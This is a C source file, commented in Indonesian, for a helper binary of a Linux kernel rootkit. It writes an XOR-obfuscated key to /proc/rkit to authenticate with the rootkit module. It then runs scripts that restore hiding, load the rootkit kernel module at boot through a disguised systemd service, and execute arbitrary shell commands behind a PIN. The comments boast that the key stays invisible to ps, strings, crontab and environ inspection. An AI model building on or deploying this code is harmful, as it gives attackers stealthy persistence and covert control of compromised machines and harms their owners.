/*
 * hlp.c - helper akses rkit (tulis auth ke /proc/rkit, lalu exec script)
 *
 * build: gcc -O2 -s -o .hlp hlp.c
 *
 * Cara pakai:
 *   .hlp r            restore-hide.sh   (cron @reboot + */10)
 *   .hlp h            health-gs.sh      (cron */10)
 *   .hlp l            rkit-load.sh      (systemd syswatch.service, saat boot)
 *   .hlp c <PIN> <cmd>  jalankan perintah dengan auth (mode owner)
 *
 * Key & PIN disimpan ter-XOR (mask0xA5+i*13) - tak tampil plaintext di strings.
 * Auth via write "key <hex>" ke /proc/rkit: TIDAK pernah masuk environment
 * sehingga /proc/*/environ, ps, crontab, strings semua bersih.
 */
#include <unistd.h>
#include <fcntl.h>
#include <string.h>

static const unsigned char Kx[16] = {
	0xac,0xa2,0x32,0xd5,0x22,0x6d,0xe1,0x50,
	0x75,0xde,0x1e,0x17,0x88,0xad,0x94,0x7f
};
static const unsigned char Px[8] = {
	0xc8,0xe3,0x56,0x89,0xe2,0x69,0x26,0x5b
};

static void dec(char *dst, const unsigned char *src, int n)
{
	static const char hx[] = "0123456789abcdef";
	int i;

	for (i = 0; i < n; i++) {
		unsigned char v = src[i] ^ (unsigned char)(0xA5 + i * 13);
		dst[i * 2] = hx[v >> 4];
		dst[i * 2 + 1] = hx[v & 15];
	}
	dst[n * 2] = '\0';
}

static void auth(void)
{
	char key[33], b[40];
	int fd;

	dec(key, Kx, 16);
	memcpy(b, "key ", 4);
	memcpy(b + 4, key, 32);
	b[36] = '\n';
	fd = open("/proc/rkit", O_WRONLY);
	if (fd >= 0) {
		write(fd, b, 37);
		close(fd);
	}
}

int main(int argc, char **argv)
{
	char mode, pin[17];

	if (argc < 2)
		return 1;
	mode = argv[1][0];
	if (mode == 'c') {
		dec(pin, Px, 8);
		if (argc < 4 || strcmp(argv[2], pin))
			return 2;
		auth();
		execl("/bin/sh", "sh", "-c", argv[3], (char *)NULL);
		return 1;
	}
	auth();
	if (mode == 'h')
		execl("/bin/sh", "sh", "/.rtkit/tools/health-gs.sh", (char *)NULL);
	else if (mode == 'l')
		execl("/bin/sh", "sh", "/.rtkit/tools/rkit-load.sh",
		      "/.rtkit/backend/newest_6x/rkit6x.ko", "modern", (char *)NULL);
	else if (mode == 'r')
		execl("/bin/sh", "sh", "/.rtkit/tools/restore-hide.sh", (char *)NULL);
	else
		return 3;
	return 1;
}
